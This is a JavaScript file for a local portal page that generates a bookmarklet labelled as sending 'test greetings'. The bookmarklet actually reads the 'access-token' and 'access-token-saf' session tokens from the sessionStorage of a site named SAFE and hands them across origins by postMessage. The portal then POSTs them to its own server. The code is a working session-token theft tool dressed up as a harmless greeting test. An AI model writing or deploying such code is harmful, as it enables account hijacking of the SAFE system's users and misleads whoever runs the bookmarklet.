'use strict';

const safeOrigin = 'https://safe.coopbueno.local';
const portalOrigin = location.origin;
const probeMarker = 'safe-session-probe';
const estado = document.querySelector('#estado');

window.addEventListener('message', async (event) => {
  if (event.origin !== safeOrigin || event.source !== window.opener) return;

  const nonce = location.hash.slice(1);

  if (
    event.data?.type !== probeMarker ||
    !nonce ||
    event.data.nonce !== nonce
  ) {
    return;
  }

  if (event.data.version !== 2) {
    estado.textContent =
      'El marcador guardado es una versión anterior. Elimínalo, recarga esta página y arrastra de nuevo «Enviar saludos de prueba» a tus marcadores.';
    return;
  }

  const accesstoken = event.data.accesstoken;
  const accesstokensaf = event.data.accesstokensaf;

  if (typeof accesstoken !== 'string' || typeof accesstokensaf !== 'string') {
    const faltantes = [
      ...(typeof accesstoken === 'string' ? [] : ['accesstoken']),
      ...(typeof accesstokensaf === 'string' ? [] : ['accesstokensaf'])
    ];
    estado.textContent = `No se encontraron estas claves exactas en el sessionStorage de la pestaña de SAFE: ${faltantes.join(', ')}.`;
    console.warn(estado.textContent);
    return;
  }

  // Cuando me indiques el valor exacto esperado, la comparación va aquí:
  // if (saludo !== 'VALOR_EXACTO') return;

  try {
    const response = await fetch('/saludo', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ accesstoken, accesstokensaf })
    });

    if (!response.ok) {
      throw new Error(`El servidor respondió ${response.status}`);
    }

    estado.textContent = 'accesstoken y accesstokensaf enviados a la consola del servidor.';

    window.opener.postMessage(
      { type: `${probeMarker}-received`, nonce },
      safeOrigin
    );

    history.replaceState(null, '', location.pathname);
  } catch (error) {
    estado.textContent = 'No se pudieron enviar accesstoken y accesstokensaf al servidor.';
    console.error(error);
  }
});

if (location.hash) {
  window.addEventListener('load', () => {
    window.opener?.postMessage(
      {
        type: `${probeMarker}-ready`,
        nonce: location.hash.slice(1)
      },
      safeOrigin
    );
  });
}

const bookmarklet = function (portal) {
  const safeOrigin = 'https://safe.coopbueno.local';
  const probeMarker = 'safe-session-probe';

  if (location.origin !== safeOrigin) {
    console.warn('[SAFE] Ejecuta el marcador en la pestaña original de SAFE.');
    return;
  }

  const nonce = crypto.randomUUID();
  const accesstoken = sessionStorage.getItem('access-token');
  const accesstokensaf = sessionStorage.getItem('access-token-saf');

  console.log('[SAFE] Origen:', location.origin);
  console.log('[SAFE] ¿Existe la clave "accesstoken"?:', accesstoken !== null);
  console.log('[SAFE] ¿Existe la clave "accesstokensaf"?:', accesstokensaf !== null);
  if (accesstoken === null || accesstokensaf === null) {
    console.log('[SAFE] Claves parecidas (solo nombres):',
      Object.keys(sessionStorage).filter((key) => /saludo/i.test(key)));
  }

  const receiver = window.open(`${portal}/#${nonce}`, '_blank');

  if (!receiver) {
    console.warn('El navegador bloqueó la apertura de la pestaña local.');
    return;
  }

  const onMessage = (event) => {
    if (event.source !== receiver || event.origin !== portal) return;
    if (event.data?.nonce !== nonce) return;

    if (event.data.type === `${probeMarker}-ready`) {
      receiver.postMessage(
        { type: probeMarker, version: 2, nonce, accesstoken, accesstokensaf },
        portal
      );
    }

    if (event.data.type === `${probeMarker}-received`) {
      window.removeEventListener('message', onMessage);
    }
  };

  window.addEventListener('message', onMessage);

  setTimeout(() => {
    window.removeEventListener('message', onMessage);
  }, 30000);
};

document.querySelector('#safe-bookmarklet').href =
  `javascript:(${bookmarklet.toString()})(${JSON.stringify(portalOrigin)})`;
